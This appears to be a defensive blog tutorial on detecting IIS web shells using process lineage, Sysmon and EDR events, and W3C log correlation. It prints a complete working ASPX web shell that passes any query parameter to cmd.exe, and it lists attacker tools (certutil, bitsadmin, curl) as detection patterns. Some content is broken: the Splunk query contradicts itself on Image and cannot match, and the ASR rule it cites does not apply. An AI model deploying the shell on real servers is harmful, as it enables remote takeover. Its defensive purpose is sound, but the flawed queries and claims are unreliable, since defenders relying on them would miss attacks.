---
title: "Detecting IIS Web Shell Execution: Telemetry, Process Lineage, and Log Correlation"
description: "A practical guide to detecting and investigating web shell activity on Windows IIS web servers using process telemetry, W3C logs, and query logic."
date: "2026-12-19"
tags: ["Cybersecurity", "Security Operations"]
category: "Cyber Security"
difficulty: "Intermediate"
author: "Abdul Muqeet Tabraiz"
image: "/images/blog/2026-12-19-detecting-iis-web-shell-execution-telemetry-process-lineage-and-log-correlation.svg"
---

Public-facing web applications are constant targets for initial access. When an attacker exploits an unauthenticated Remote Code Execution (RCE) vulnerability or a file upload bypass on a Windows server running Internet Information Services (IIS), their immediate goal is often persistence and interactive access. The most common mechanism to achieve this is dropping a web shell.

A web shell acts as an HTTP-accessible backdoor. Once placed in a web-accessible directory, it allows an adversary to execute system commands, pivot through the network, or exfiltrate data—all disguised as standard web traffic.

Detecting web shell activity requires bridging the gap between web server access logs and endpoint telemetry. Relying on either log source in isolation leaves significant blind spots.

---

## The Execution Mechanics of an IIS Web Shell

To detect web shells effectively, you need to understand how IIS processes HTTP requests and executes underlying system commands.

IIS uses application pools to isolate web applications. Each application pool runs as a worker process named `w3wp.exe`. When a request arrives for a static resource like an image or standard HTML file, IIS reads the file from disk and returns it. When a request arrives for a dynamic script—such as an `.aspx`, `.ashx`, or `.asmx` file—IIS passes the request to the .NET CLR (Common Language Runtime) inside the corresponding `w3wp.exe` process.

If an attacker uploads a malicious `.aspx` script containing code similar to this:

```csharp
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
    void Page_Load(object sender, EventArgs e) {
        string cmd = Request.QueryString["cmd"];
        if (!string.IsNullOrEmpty(cmd)) {
            Process StartInfo = new Process();
            StartInfo.StartInfo.FileName = "cmd.exe";
            StartInfo.StartInfo.Arguments = "/c " + cmd;
            StartInfo.StartInfo.RedirectStandardOutput = true;
            StartInfo.StartInfo.UseShellExecute = false;
            Process p = Process.Start(StartInfo.StartInfo);
            string output = p.StandardOutput.ReadToEnd();
            Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
        }
    }
</script>
```

When an HTTP GET request hits `https://example.com/uploads/shell.aspx?cmd=whoami`, the execution flow unfolds as follows:

1. `w3wp.exe` receives the HTTP request.
2. The .NET framework parses and compiles the script in memory.
3. The script calls `System.Diagnostics.Process.Start()`.
4. `w3wp.exe` spawns `cmd.exe` as a child process.
5. `cmd.exe` executes `whoami.exe` and pipes the output back to `w3wp.exe`.
6. `w3wp.exe` packs the output into the HTTP response body returned to the attacker.

This parent-child relationship (`w3wp.exe` $\rightarrow$ `cmd.exe`) is the single most reliable process creation signal for traditional web shell activity on Windows servers.

---

## Endpoint Telemetry: Identifying Anomalous Process Lineage

Under normal operations, an IIS worker process (`w3wp.exe`) serves HTTP requests, connects to backend databases, and occasionally writes temporary files or logs. A standard IIS worker process rarely needs to spawn a command-line interpreter, scripting host, or network discovery utility.

### Primary Telemetry Sources

- **Windows Security Event ID 4688** (Process Creation with Command Line Auditing enabled)
- **Sysmon Event ID 1** (Process Creation)
- **EDR Process Activity Events**

### High-Confidence Detection Pattern

Watch for `w3wp.exe` acting as a parent process to any of the following binary categories:

- **Command Interpreters:** `cmd.exe`, `powershell.exe`, `pwsh.exe`
- **Reconnaissance Tools:** `whoami.exe`, `net.exe`, `net1.exe`, `ipconfig.exe`, `systeminfo.exe`, `nltest.exe`
- **Utility / Transfer Binaries:** `certutil.exe`, `bitsadmin.exe`, `curl.exe`, `tar.exe`
- **Compilation / Administrative Tools:** `csc.exe`, `vbc.exe`, `wmic.exe`

### Example KQL Query (Microsoft Sentinel / Defender for Endpoint)

```kql
DeviceProcessEvents
| where ParentFileName =~ "w3wp.exe"
| where FileName in~ (
    "cmd.exe", "powershell.exe", "pwsh.exe", 
    "whoami.exe", "net.exe", "net1.exe", 
    "ipconfig.exe", "systeminfo.exe", "certutil.exe"
)
| project Timestamp, DeviceName, AccountName, ParentFileName, ProcessCommandLine, InitiatingProcessCommandLine
| sort by Timestamp desc
```

### Example Splunk Search (SPL)

```spl
index=win_logs EventCode=1 Image="*\\w3wp.exe" 
| search ParentImage="*\\w3wp.exe" AND (Image="*\\cmd.exe" OR Image="*\\powershell.exe" OR Image="*\\whoami.exe" OR Image="*\\net.exe")
| table _timeHost User ParentImage Image CommandLine
```

### Account Context Matters

Pay attention to the process user context. By default, IIS application pools run under virtual accounts like `IIS APPPOOL\DefaultAppPool` or localized services like `NT AUTHORITY\NETWORK SERVICE`. 

If you observe `w3wp.exe` spawning child processes under high-privilege credentials like `NT AUTHORITY\SYSTEM` or a domain administrator account, the application pool identity has likely been misconfigured or privilege escalation has already occurred.

---

## Correlating Endpoint Telemetry with IIS W3C Logs

A process alert showing `w3wp.exe` spawning `whoami.exe` confirms command execution, but it does not immediately tell you *which* web shell file was called or *who* issued the request. 

To answer those questions, you must correlate the endpoint timestamp with the IIS W3C access logs.

IIS W3C logs are usually stored at:
`C:\inetpub\logs\LogFiles\W3SVC<SiteID>\u_ex<YYMMDD>.log`

### Step-by-Step Correlation Workflow

#### Step 1: Record the UTC Timestamp of the Child Process
Endpoint logs record event times in UTC (or local system time). Assume Sysmon records `cmd.exe` execution at `2026-12-19 14:22:05.123 UTC`.

#### Step 2: Search IIS Logs Around That Window
IIS W3C log timestamps are natively written in UTC. Search the log file corresponding to that time window ($\pm 5$ seconds) for dynamic script hits.

```text
#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-bytes cs-bytes time-taken
2026-12-19 14:22:05 192.168.1.50 GET /uploads/avatar_382.aspx cmd=whoami 443 - 198.51.100.44 Mozilla/5.0 - 200 452 380 45
```

#### Step 3: Analyze Key IIS Log Fields

- **`cs-uri-stem` (`/uploads/avatar_382.aspx`):** Reveals the path of the web shell. An `.aspx` file in an `/uploads/` or `/images/` directory is an immediate indicator of a file upload compromise.
- **`c-ip` (`198.51.100.44`):** Identifies the external IP address of the attacker.
- **`cs-method` and `sc-bytes` / `cs-bytes`:** Web shell traffic often exhibits high `cs-bytes` (large request payloads during file uploads) or unusually high `sc-bytes` (large responses when command outputs are returned).
- **`sc-status`:** A status code of `200` confirms the script executed successfully.

---

## Telemetry Gaps and Advanced Web Shell Variants

Relying exclusively on process creation monitoring leaves critical detection gaps. Modern threat actors use techniques specifically designed to avoid spawning child processes.

### 1. In-Memory Web Shells (Memory-Only Backdoors)
Instead of executing `cmd.exe`, an attacker can upload a C# script that uses .NET Reflection to load assembly code directly into the `w3wp.exe` process space. 

Alternatively, attackers can install a custom IIS `IHttpModule` or `IHttpHandler`. These components hook directly into the IIS request pipeline. When a request containing a specific header or parameter arrives, the malicious module executes code directly inside the worker process without launching an external binary.

**Detection Mitigation:**
- Monitor IIS configuration changes (`C:\Windows\System32\inetsrv\config\applicationHost.config` and web application `web.config` files).
- Watch for execution of `appcmd.exe` or PowerShell modules installing new global IIS modules (`Register-InMemoryModule` or `gacutil.exe`).
- Use EDR capabilities that scan process memory space for unbacked executable code within `w3wp.exe`.

### 2. File Creation Monitoring
Detecting the web shell *before* it is executed minimizes damage. Monitor directory locations where web application files reside.

- **Sysmon Event ID 11** (FileCreate)
- Filter for file writes where `TargetFilename` ends in `.aspx`, `.ashx`, `.asmx`, `.asp`, `.php`, or `.phtml` within directories like `C:\inetpub\wwwroot\...`.
- Pay special attention if the process writing the script file is `w3wp.exe` itself. This indicates the web application received a file via an upload form and saved it directly into the web root.

```kql
DeviceFileEvents
| where FolderPath has "inetpub\\wwwroot" or FolderPath has "w3wp"
| where FileName endswith ".aspx" or FileName endswith ".ashx" or FileName endswith ".config"
| where InitiatingProcessFileName =~ "w3wp.exe"
| project Timestamp, DeviceName, FolderPath, FileName, InitiatingProcessAccountName
```

---

## Common False Positives

When tuning web shell detection rules, you will occasionally encounter legitimate administrative or application behavior that triggers child process alerts under `w3wp.exe`.

### 1. Legitimate Administrative Utilities
Some enterprise ASP.NET applications run background tasks that invoke external tools. Examples include:
- Generating PDFs using command-line utilities like `wkhtmltopdf.exe`.
- Compiling code dynamically using `csc.exe` during initial deployment or updates.
- Compressing files using `7z.exe` or `zip.exe`.

**Handling Strategy:** Do not create blanket suppressions for `w3wp.exe` parent processes. Instead, baseline the full command line, parent path, and exact binary invoked. Allowlist specific binaries only when accompanied by expected, exact argument structures.

### 2. Standard ASP.NET Dynamic Compilation
When an ASP.NET application is updated, IIS may launch `csc.exe` (C# Compiler) or `cvtres.exe` under `w3wp.exe` to compile updated `.aspx` pages into temporary DLLs inside `C:\Windows\Microsoft.NET\Framework64\...`.

This is normal system behavior. Filter out `csc.exe` **only** if the command line points to legitimate ASP.NET temporary directories and is executed by standard system service accounts.

---

## Defensive Recommendations

To harden IIS servers against web shell deployment and limit the blast radius of a potential breach, implement these core controls:

1. **Restrict Application Pool Account Rights:**
   Ensure IIS Application Pools run using least-privilege identities (`IIS APPPOOL\<PoolName>`). Never run application pools as `LocalSystem` or `Administrator`.

2. **Disable Executable Permissions on Upload Folders:**
   If your application allows user file uploads (e.g., profile pictures or documents), store those uploads outside the web root, or explicitly disable script execution permissions on the upload folder within IIS handler mappings.

3. **Deploy Attack Surface Reduction (ASR) / EDR Block Rules:**
   If using Microsoft Defender for Endpoint, enable the ASR rule *Block Adobe Reader from creating child processes* and generic process creation controls. Configure your EDR to alert or block child process generation originating from `w3wp.exe`.

4. **Enable Comprehensive IIS Logging:**
   Ensure IIS logs capture all relevant request details, including `cs-bytes`, `sc-bytes`, and `time-taken`. Forward these logs to your SIEM alongside endpoint process events to ensure real-time log correlation.

---

## Summary

Web shell detection highlights the necessity of multi-layered telemetry. While endpoint logs highlight the initial anomaly—an IIS worker process spawning command-line utilities—web access logs supply the contextual detail needed to isolate the malicious file and reconstruct the attacker's actions. Monitoring process lineage, watching web root file modifications, and enforcing least privilege on web worker accounts remain the most effective defensive posture against web shell persistence.
